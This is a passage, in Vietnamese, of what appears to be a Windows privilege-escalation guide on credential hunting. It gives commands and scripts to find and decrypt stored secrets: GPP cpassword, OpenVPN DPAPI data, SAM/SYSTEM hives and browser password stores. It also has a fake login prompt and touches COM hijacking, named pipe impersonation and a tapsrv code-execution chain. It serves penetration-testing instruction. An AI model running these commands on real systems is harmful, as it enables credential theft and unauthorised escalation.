C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Bạn cũng có thể tìm kiếm các tệp này bằng **metasploit**: _post/windows/gather/enum_unattend_

Nội dung ví dụ:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam--system-backups"></span>Bản sao lưu SAM và SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Các tệp sao lưu Windows Imaging (`.wim`) có thể đọc được cũng có thể chứa các hive `SAM`, `SECURITY` và `SYSTEM` ngoại tuyến. Ưu tiên kiểm tra các thư mục sao lưu hoặc ảnh đĩa có thể truy cập cục bộ, đồng thời xem **tên các mục bên trong** ảnh trước khi giải nén bất kỳ thứ gì; chỉ riêng tên tệp `.wim` không chứng minh rằng các hive bị lộ, còn các ảnh thông thường như `install.wim`, `boot.wim` và ảnh khôi phục thường là manh mối sai. Một thư mục chia sẻ SMB là một đường dẫn truy cập riêng biệt và chỉ nên được kiểm tra khi thư mục chia sẻ đó nằm trong phạm vi kiểm tra. Tham khảo [hướng dẫn về ảnh Windows](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) và [tài liệu tham khảo về tệp registry hive](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives) của Microsoft.

### <span class="translation-source-anchor" id="cloud-credentials"></span>Thông tin xác thực đám mây

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### <span class="translation-source-anchor" id="mcafee-sitelistxml"></span>Danh sách trang web của McAfee.xml

Tìm tệp có tên **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Mật khẩu GPP được lưu trong bộ nhớ đệm

Trước đây có một tính năng cho phép triển khai tài khoản quản trị viên cục bộ tùy chỉnh trên một nhóm máy tính thông qua Group Policy Preferences (GPP). Tuy nhiên, phương thức này có những lỗ hổng bảo mật nghiêm trọng. Thứ nhất, các Group Policy Object (GPO), được lưu dưới dạng tệp XML trong SYSVOL, có thể được bất kỳ người dùng miền nào truy cập. Thứ hai, mật khẩu trong các GPP này được mã hóa bằng AES256 với khóa mặc định đã được công bố rộng rãi, nên bất kỳ người dùng nào đã xác thực cũng có thể giải mã. Điều này gây ra rủi ro nghiêm trọng, vì người dùng có thể giành được các đặc quyền cao hơn.

Để giảm thiểu rủi ro này, một hàm đã được phát triển để quét các tệp GPP được lưu trong bộ nhớ đệm cục bộ, có trường "cpassword" không rỗng. Khi tìm thấy tệp như vậy, hàm sẽ giải mã mật khẩu và trả về một đối tượng PowerShell tùy chỉnh. Đối tượng này bao gồm thông tin chi tiết về GPP và vị trí của tệp, hỗ trợ xác định và khắc phục lỗ hổng bảo mật này.

Tìm trong `C:\ProgramData\Microsoft\Group Policy\history` hoặc trong _**C:\Documents và Settings\All Users\Application Data\Microsoft\Group Policy\history** (trước Windows Vista)_ các tệp sau:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Để giải mã cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Dùng crackmapexec để lấy mật khẩu:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>Cấu hình web IIS

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Ví dụ về web.config có thông tin xác thực:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Các bản sao lưu lưu trữ trong thư mục gốc web IIS

Một bản sao lưu ZIP cũ được đặt trực tiếp trong thư mục gốc web đang phục vụ có thể làm lộ các tệp cấu hình trước đây và thông tin xác thực có thể tái sử dụng. Hãy kiểm tra đường dẫn vật lý đã cấu hình cho trang web và xem bản lưu trữ có thực sự truy cập được qua HTTP hay không trước khi coi đó là một vụ lộ lọt. Đường dẫn mặc định `C:\inetpub\wwwroot` chỉ là một vị trí cần kiểm tra. Có thể nhanh chóng lập danh sách tên và kích thước tệp cục bộ mà không cần mở các bản lưu trữ:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Tên bản lưu trữ không chứng minh rằng bên trong có thông tin bí mật hoặc thông tin xác thực thu được sẽ cấp quyền cao hơn.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>Thông tin xác thực OpenVPN

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Nhật ký

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="ask-for-credentials"></span>Yêu cầu thông tin xác thực

Bạn luôn có thể **yêu cầu người dùng nhập thông tin xác thực của họ hoặc của một người dùng khác** nếu bạn nghĩ rằng họ có thể biết (lưu ý rằng việc **yêu cầu** trực tiếp **thông tin xác thực** từ khách hàng thực sự **rủi ro**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Các tên tệp có thể chứa thông tin xác thực**

Các tệp từng chứa **mật khẩu** ở dạng **văn bản thuần** hoặc **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

#### <span class="translation-source-anchor" id="filename-list-variant-without-the-password-safe-extension"></span>Biến thể danh sách tên tệp không có phần mở rộng Password Safe

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
%WINDIR%\repair\software, %WINDIR%\repair\security
%WINDIR%\iis6.log
%WINDIR%\system32\config\AppEvent.Evt
%WINDIR%\system32\config\SecEvent.Evt
%WINDIR%\system32\config\default.sav
%WINDIR%\system32\config\security.sav
%WINDIR%\system32\config\software.sav
%WINDIR%\system32\config\system.sav
%WINDIR%\system32\CCM\logs\*.log
%USERPROFILE%\ntuser.dat
%USERPROFILE%\LocalS~1\Tempor~1\Content.IE5\index.dat
```

Cơ sở dữ liệu Password Safe v3 thường sử dụng phần mở rộng `.psafe3`. Hãy xem tên tệp khớp là một ứng viên kho lưu trữ được mã hóa; sự hiện diện của tệp không chứng minh rằng bạn có thể đọc, mở khóa hoặc sử dụng bất kỳ thông tin xác thực nào được lưu trữ trong đó. Khi xem xét nơi lưu trữ các tệp như vậy, hãy kiểm tra các hồ sơ người dùng có thể truy cập và các thư mục gốc chia sẻ tệp đã được cấu hình.

Tệp KeePass `.kdbx` có thể đọc được cũng chỉ là một manh mối về kho lưu trữ được mã hóa. Để mở khóa, cần có mật khẩu chính thực tế cùng mọi tệp khóa hoặc yếu tố tài khoản đã được cấu hình. Nếu quá trình rà soát được cấp phép phát hiện một cặp hàm băm LM:NT trong một mục, hãy xác minh tài khoản được nêu tên và xem hàm băm NT còn hiệu lực cũng như được dịch vụ NTLM của mục tiêu chấp nhận hay không trước khi cân nhắc [pass-the-hash](../ntlm/README.md#pass-the-hash). Một mục trong kho lưu trữ tự nó không cấp quyền Quản trị viên hoặc SYSTEM; quyền truy cập dịch vụ từ xa, quyền tài khoản và mọi bước thực thi dịch vụ riêng biệt cũng phải được đáp ứng. Bản kiểm kê nên báo cáo đường dẫn và khả năng đọc của kho lưu trữ, chứ không in cơ sở dữ liệu hoặc thông tin xác thực được lưu trữ.

Tìm kiếm tất cả các tệp được đề xuất:

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == *.psafe3 == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

#### <span class="translation-source-anchor" id="search-command-variant-without-the-password-safe-extension"></span>Biến thể lệnh tìm kiếm không có phần mở rộng Password Safe

```
cd C:\
dir /s/b /A:-D RDCMan.settings == *.rdg == *_history* == httpd.conf == .htpasswd == .gitconfig == .git-credentials == Dockerfile == docker-compose.yml == access_tokens.db == accessTokens.json == azureProfile.json == appcmd.exe == scclient.exe == *.gpg$ == *.pgp$ == *config*.php == elasticsearch.y*ml == kibana.y*ml == *.p12$ == *.cer$ == known_hosts == *id_rsa* == *id_dsa* == *.ovpn == tomcat-users.xml == web.config == *.kdbx == KeePass.config == Ntds.dit == SAM == SYSTEM == security == software == FreeSSHDservice.ini == sysprep.inf == sysprep.xml == *vnc*.ini == *vnc*.c*nf* == *vnc*.txt == *vnc*.xml == php.ini == https.conf == https-xampp.conf == my.ini == my.cnf == access.log == error.log == server.xml == ConsoleHost_history.txt == pagefile.sys == NetSetup.log == iis6.log == AppEvent.Evt == SecEvent.Evt == default.sav == security.sav == software.sav == system.sav == ntuser.dat == index.dat == bash.exe == wsl.exe 2>nul | findstr /v ".dll"
```

```
Get-Childitem –Path C:\ -Include *unattend*,*sysprep* -File -Recurse -ErrorAction SilentlyContinue | where {($_.Name -like "*.xml" -or $_.Name -like "*.txt" -or $_.Name -like "*.ini")}
```

### <span class="translation-source-anchor" id="credentials-in-the-recyclebin"></span>Thông tin xác thực trong Thùng rác

Bạn cũng nên kiểm tra Thùng rác để tìm thông tin xác thực bên trong

Kiểm tra các mục trong Thùng rác có thể truy cập được để tìm bản sao lưu đã xóa và tệp lưu trữ cấu hình, cũng như các tệp có tên nhắc rõ đến thông tin xác thực. Một bản sao lưu `.7z`, `.zip` hoặc `.rar` hữu ích có thể đã tồn tại nhiều tháng và có tên tệp thông thường. Windows lưu đường dẫn gốc và thời điểm xóa trong bản ghi `$I`, còn tệp đã xóa được lưu dưới dạng mục `$R` đi kèm; hãy kiểm tra siêu dữ liệu và quyền đọc hiện tại của danh tính trước khi mở kho lưu trữ. Khả năng hiển thị phụ thuộc vào ổ đĩa, SID người dùng và quyền tệp, vì vậy danh sách trống không chứng minh rằng không có bản sao lưu nào có thể khôi phục. Hãy xem tên kho lưu trữ là một ứng viên cần rà soát, chứ không phải bằng chứng rằng nó chứa bí mật hợp lệ.

Tệp `.pfx` đã xóa nhưng vẫn có thể truy cập cũng có thể là manh mối về **ký mã** . Nếu khóa chứa khóa riêng tư có thể truy cập được, khóa đó có thể ký một tập lệnh PowerShell đã bị sửa đổi; [PowerShell yêu cầu chứng chỉ ký mã có khóa riêng tư](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/set-authenticodesignature), và [các quy tắc nhà phát hành của AppLocker đánh giá danh tính người ký và phạm vi quy tắc](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/understanding-the-publisher-rule-condition-in-applocker). Để thực thi giữa các tài khoản, danh tính hiện tại phải có quyền sửa đổi chính xác tập lệnh đó, phải có quy tắc đang có hiệu lực chấp nhận chữ ký thu được cho tập lệnh và tài khoản đích, đồng thời phải có tác vụ đã lên lịch hoặc tiến trình có đặc quyền cao hơn khác thực sự chạy tập lệnh đó. Chỉ riêng tên tệp `.pfx`, chủ thể chứng chỉ hoặc tập lệnh có thể ghi không đủ để xác lập chuỗi này. Hãy xem xét siêu dữ liệu, ACL, chính sách và lệnh đã lên lịch trước khi mở tài liệu khóa riêng tư hoặc kích hoạt tác vụ.

Ngoài ra, hãy kiểm tra cơ sở dữ liệu hồ sơ ứng dụng nhắn tin, ghi chú và tệp đã nhận có thể truy cập để tìm manh mối về thông tin xác thực. Bản xuất khóa khôi phục BitLocker có thể được lưu dưới dạng HTML hoặc TXT, đôi khi nằm trong một tệp lưu trữ sao lưu có tên. Tài liệu như vậy có thể cung cấp quyền truy cập vào một ổ dữ liệu được mã hóa riêng biệt chứa các bản sao lưu cũ; chỉ kiểm tra ổ đĩa và tệp lưu trữ khi được phép truy cập. Nếu bản sao lưu có chứa `NTDS.dit`, việc khôi phục thông tin xác thực miền ngoại tuyến cũng cần tổ hive `SYSTEM` tương ứng, như mô tả trong [quy trình sao lưu và nhóm đặc quyền](../active-directory-methodology/privileged-groups-and-token-privileges.md). Chỉ tên tệp và một ổ đĩa bị khóa không đủ để chứng minh có khóa khôi phục dùng được hoặc bản sao lưu miền.

Để **khôi phục mật khẩu** được nhiều chương trình lưu, bạn có thể dùng: [http://www.nirsoft.net/password_recovery_tools.html](http://www.nirsoft.net/password_recovery_tools.html)

### <span class="translation-source-anchor" id="inside-the-registry"></span>Bên trong sổ đăng ký

**Các khóa sổ đăng ký khác có thể chứa thông tin xác thực**

```bash
reg query "HKCU\Software\ORL\WinVNC3\Password"
reg query "HKLM\SYSTEM\CurrentControlSet\Services\SNMP" /s
reg query "HKCU\Software\TightVNC\Server"
reg query "HKCU\Software\OpenSSH\Agent\Key"
```

[**Trích xuất khóa OpenSSH từ sổ đăng ký.**](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)

### <span class="translation-source-anchor" id="browsers-history"></span>Lịch sử trình duyệt

Bạn nên kiểm tra các cơ sở dữ liệu lưu mật khẩu của **Chrome hoặc Firefox** .\
Bạn nên kiểm tra các cơ sở dữ liệu lưu mật khẩu của **Chrome, Edge hoặc Firefox** .\
Đồng thời kiểm tra lịch sử, dấu trang và mục yêu thích của trình duyệt; có thể một số **mật khẩu được** lưu ở đó.

Với hồ sơ Edge **Default** thông thường của người dùng hiện tại, `Login Data` nằm trong `%LOCALAPPDATA%\Microsoft\Edge\User Data\Default`, còn `Local State` nằm trong thư mục cha `User Data`. [Microsoft ghi lại vị trí hồ sơ mặc định](https://learn.microsoft.com/en-us/deployedge/edge-learnmore-create-user-directory-vars); một hồ sơ khác hoặc chính sách `UserDataDir` có thể thay đổi vị trí này. Việc tệp hiện diện chỉ là manh mối về kho thông tin xác thực: hãy xác nhận rằng các tệp có thể đọc được, ngữ cảnh DPAPI của người dùng liên quan hoặc tài liệu khóa khác được phép sử dụng, và liệu thông tin đăng nhập đã lưu có thuộc về một tài khoản có đặc quyền cao hơn hay không. Chỉ liệt kê đường dẫn không nhất thiết phải mở cơ sở dữ liệu hoặc in mật khẩu đã giải mã.

Đối với Firefox, [Mozilla ghi rõ](https://support.mozilla.org/en-US/kb/recovering-important-data-from-an-old-profile) rằng `key4.db` và `logins.json` trong hồ sơ là cặp tệp khóa và thông tin đăng nhập được mã hóa. Sự hiện diện của chúng chỉ là manh mối: hãy kiểm tra xem cả hai tệp có đọc được không, có mục đã lưu hay không, và Mật khẩu chính có bảo vệ khóa hay không trước khi kết luận rằng thông tin xác thực có thể sử dụng được. Nếu thông tin xác thực khôi phục được thuộc về tài khoản miền, hãy xem xét riêng các quyền kiểm soát nhóm có hiệu lực của tài khoản đó và [quyền đọc hoặc giải mã mật khẩu LAPS](../active-directory-methodology/laps.md) của nhóm; chỉ các dấu vết trình duyệt không đủ để xác lập con đường đạt quyền quản trị.

Công cụ trích xuất mật khẩu từ trình duyệt:

- Mimikatz: `dpapi::chrome`
- [**SharpWeb**](https://github.com/djhohnstein/SharpWeb)
- [**SharpChromium**](https://github.com/djhohnstein/SharpChromium)
- [**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI)

### <span class="translation-source-anchor" id="com-dll-overwriting"></span>**Ghi đè DLL COM**

**Component Object Model (COM)** là một công nghệ được tích hợp trong hệ điều hành Windows, cho phép **giao tiếp liên thành phần** giữa các thành phần phần mềm được viết bằng những ngôn ngữ khác nhau. Mỗi thành phần COM được **nhận dạng thông qua mã định danh lớp (CLSID)** và mỗi thành phần cung cấp chức năng thông qua một hoặc nhiều giao diện, được nhận dạng bằng mã định danh giao diện (IID).

Các lớp và giao diện COM được định nghĩa trong registry lần lượt dưới **HKEY\CLASSES\ROOT\CLSID** và **HKEY\CLASSES\ROOT\Interface** . Registry này được tạo bằng cách hợp nhất **HKEY\LOCAL\MACHINE\Software\Classes** + **HKEY\CURRENT\USER\Software\Classes** = **HKEY\CLASSES\ROOT.**

Bên trong các CLSID của registry này, bạn có thể tìm thấy khóa con **InProcServer32** , chứa **giá trị mặc định** trỏ đến một **DLL** và một giá trị có tên **ThreadingModel** , có thể là **Apartment** (đơn luồng), **Free** (đa luồng), **Both** (đơn hoặc đa luồng) hoặc **Neutral** (không phụ thuộc luồng).

![Lịch sử trình duyệt - Ghi đè DLL COM: Bên trong các CLSID của registry này, bạn có thể tìm thấy khóa con InProcServer32, chứa giá trị mặc định trỏ đến một DLL và một giá trị...](<../../images/image (729).png>)

Về cơ bản, nếu bạn có thể **ghi đè bất kỳ DLL nào** sắp được thực thi, bạn có thể **leo thang đặc quyền** nếu DLL đó được thực thi bởi một người dùng khác.

Để tìm hiểu cách kẻ tấn công sử dụng COM Hijacking làm cơ chế duy trì quyền truy cập, hãy xem:


{{#ref}}
com-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="generic-password-search-in-files-and-registry"></span>**Tìm kiếm mật khẩu chung trong tệp và registry**

**Tìm kiếm nội dung tệp**

```bash
cd C:\ & findstr /SI /M "password" *.xml *.ini *.txt
findstr /si password *.xml *.ini *.txt *.config
findstr /spin "password" *.*
```

**Tìm kiếm tệp theo tên tệp cụ thể**

```bash
dir /S /B *pass*.txt == *pass*.xml == *pass*.ini == *cred* == *vnc* == *.config*
where /R C:\ user.txt
where /R C:\ *.ini
```

**Tìm kiếm tên khóa và mật khẩu trong registry**

```bash
REG QUERY HKLM /F "password" /t REG_SZ /S /K
REG QUERY HKCU /F "password" /t REG_SZ /S /K
REG QUERY HKLM /F "password" /t REG_SZ /S /d
REG QUERY HKCU /F "password" /t REG_SZ /S /d
```

### <span class="translation-source-anchor" id="tools-that-search-for-passwords"></span>Công cụ tìm kiếm mật khẩu

[**Plugin MSF-Credentials**](https://github.com/carlospolop/MSF-Credentials) **là một plugin msf** tôi đã tạo plugin này để **tự động chạy mọi mô-đun POST của Metasploit tìm kiếm thông tin xác thực** trên máy nạn nhân.\
[**Winpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite) tự động tìm kiếm tất cả các tệp chứa mật khẩu được đề cập trên trang này.\
[**Lazagne**](https://github.com/AlessandroZ/LaZagne) là một công cụ tuyệt vời khác để trích xuất mật khẩu từ hệ thống.

Công cụ [**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) tìm kiếm **các phiên**, **tên người dùng** và **mật khẩu** của một số công cụ lưu dữ liệu này dưới dạng văn bản thuần (PuTTY, WinSCP, FileZilla, SuperPuTTY và RDP)

```bash
Import-Module path\to\SessionGopher.ps1;
Invoke-SessionGopher -Thorough
Invoke-SessionGopher -AllDomain -o
Invoke-SessionGopher -AllDomain -u domain.com\adm-arvanaghi -p s3cr3tP@ss
```

## <span class="translation-source-anchor" id="leaked-handlers"></span>Thông tin xử lý bị rò rỉ

Hãy tưởng tượng một **tiến trình chạy dưới quyền SYSTEM mở một tiến trình mới** (`OpenProcess()`) với **toàn quyền truy cập**. Tiến trình đó **cũng tạo một tiến trình mới** (`CreateProcess()`) **với quyền hạn thấp nhưng kế thừa tất cả handle đang mở của tiến trình chính**.\
Sau đó, nếu bạn có **toàn quyền truy cập vào tiến trình có quyền hạn thấp**, bạn có thể lấy **handle đang mở tới tiến trình có quyền cao đã được tạo** bằng `OpenProcess()` và **tiêm shellcode**.\
[Đọc ví dụ này để biết thêm thông tin về **cách phát hiện và khai thác lỗ hổng này**.](leaked-handle-exploitation.md)\
[Đọc **bài đăng khác này để xem phần giải thích đầy đủ hơn về cách kiểm tra và lạm dụng thêm các handle đang mở của tiến trình và luồng được kế thừa với những mức quyền khác nhau (không chỉ toàn quyền truy cập)**](http://dronesec.pw/blog/2019/08/22/exploiting-leaked-process-and-thread-handles/).

## <span class="translation-source-anchor" id="named-pipe-client-impersonation"></span>Giả mạo danh tính máy khách Named Pipe

Các vùng bộ nhớ dùng chung, được gọi là **pipe**, cho phép các tiến trình giao tiếp và truyền dữ liệu.

Windows cung cấp tính năng có tên **Named Pipes**, cho phép các tiến trình không liên quan chia sẻ dữ liệu, kể cả qua các mạng khác nhau. Cơ chế này tương tự kiến trúc máy khách/máy chủ, với các vai trò được gọi là **máy chủ named pipe** và **máy khách named pipe**.

Khi dữ liệu được **máy khách** gửi qua pipe, **máy chủ** thiết lập pipe có thể **mạo danh** **máy khách**, nếu có quyền **SeImpersonate** cần thiết. Việc xác định một **tiến trình có quyền cao** giao tiếp qua pipe mà bạn có thể giả lập tạo cơ hội để **nâng cao đặc quyền** bằng cách mạo danh tiến trình đó khi nó tương tác với pipe do bạn thiết lập. Bạn có thể tìm thấy các hướng dẫn hữu ích về cách thực hiện kiểu tấn công này [**tại đây**](named-pipe-client-impersonation.md) và [**tại đây**](#from-high-integrity-to-system).

Ngoài ra, công cụ sau đây cho phép **chặn giao tiếp named pipe bằng một công cụ như Burp:** [**https://github.com/gabriel-sztejnworcel/pipe-intercept**](https://github.com/gabriel-sztejnworcel/pipe-intercept) **và công cụ này cho phép liệt kê và xem tất cả pipe để tìm cách nâng cao đặc quyền** [**https://github.com/cyberark/PipeViewer**](https://github.com/cyberark/PipeViewer)

## <span class="translation-source-anchor" id="telephony-tapsrv-remote-dword-write-to-rce"></span>Ghi DWORD từ xa qua Telephony tapsrv để thực thi mã từ xa (RCE)

Dịch vụ Telephony (TapiSrv) ở chế độ máy chủ cung cấp `\\pipe\\tapsrv` (MS-TRP). Máy khách từ xa đã xác thực có thể khai thác đường dẫn sự kiện bất đồng bộ dựa trên mailslot để biến `ClientAttach` thành thao tác **ghi 4 byte** tùy ý vào bất kỳ tệp hiện có nào mà `NETWORK SERVICE` có thể ghi, sau đó giành quyền quản trị Telephony và tải DLL tùy ý dưới danh tính dịch vụ. Quy trình đầy đủ:

- Gọi `ClientAttach` với `pszDomainUser` được đặt thành đường dẫn hiện có có thể ghi → dịch vụ mở tệp đó bằng `CreateFileW(..., OPEN_EXISTING)` và dùng nó để ghi sự kiện bất đồng bộ.
- Mỗi sự kiện ghi `InitContext` do kẻ tấn công kiểm soát, lấy từ `Initialize`, vào handle đó. Đăng ký ứng dụng line bằng `LRegisterRequestRecipient` (`Req_Func 61`), kích hoạt `TRequestMakeCall` (`Req_Func 121`), lấy dữ liệu qua `GetAsyncEvents` (`Req_Func 0`), sau đó hủy đăng ký/tắt dịch vụ để lặp lại các lần ghi có tính xác định.
- Thêm tài khoản của bạn vào `[TapiAdministrators]` trong `C:\Windows\TAPI\tsec.ini`, kết nối lại, rồi gọi `GetUIDllName` với đường dẫn DLL tùy ý để thực thi `TSPI_providerUIIdentify` dưới danh tính `NETWORK SERVICE`.

Thông tin chi tiết:

{{#ref}}
telephony-tapsrv-arbitrary-dword-write-to-rce.md
{{#endref}}

## <span class="translation-source-anchor" id="misc"></span>Khác

### <span class="translation-source-anchor" id="file-extensions-that-could-execute-stuff-in-windows"></span>Các phần mở rộng tệp có thể thực thi nội dung trong Windows

Xem trang **[https://filesec.io/](https://filesec.io/)**

### <span class="translation-source-anchor" id="protocol-handler--shellexecute-abuse-via-markdown-renderers"></span>Lạm dụng trình xử lý giao thức / ShellExecute thông qua trình kết xuất Markdown

Các liên kết Markdown có thể nhấp được chuyển tiếp đến `ShellExecuteExW` có thể kích hoạt các trình xử lý URI nguy hiểm (`file:`, `ms-appinstaller:` hoặc bất kỳ lược đồ nào đã đăng ký) và thực thi các tệp do kẻ tấn công kiểm soát dưới quyền người dùng hiện tại. Xem:

{{#ref}}
../protocol-handler-shell-execute-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="monitoring-command-lines-for-passwords"></span>**Theo dõi dòng lệnh để tìm mật khẩu**

Khi có được shell dưới quyền một người dùng, có thể có các tác vụ đã lên lịch hoặc quy trình khác đang chạy và **truyền thông tin xác thực qua dòng lệnh**. Tập lệnh bên dưới ghi lại dòng lệnh của các quy trình cứ mỗi hai giây, so sánh trạng thái hiện tại với trạng thái trước đó và xuất ra mọi điểm khác biệt.

```bash
while($true)
{
  $process = Get-WmiObject Win32_Process | Select-Object CommandLine
  Start-Sleep 1
  $process2 = Get-WmiObject Win32_Process | Select-Object CommandLine
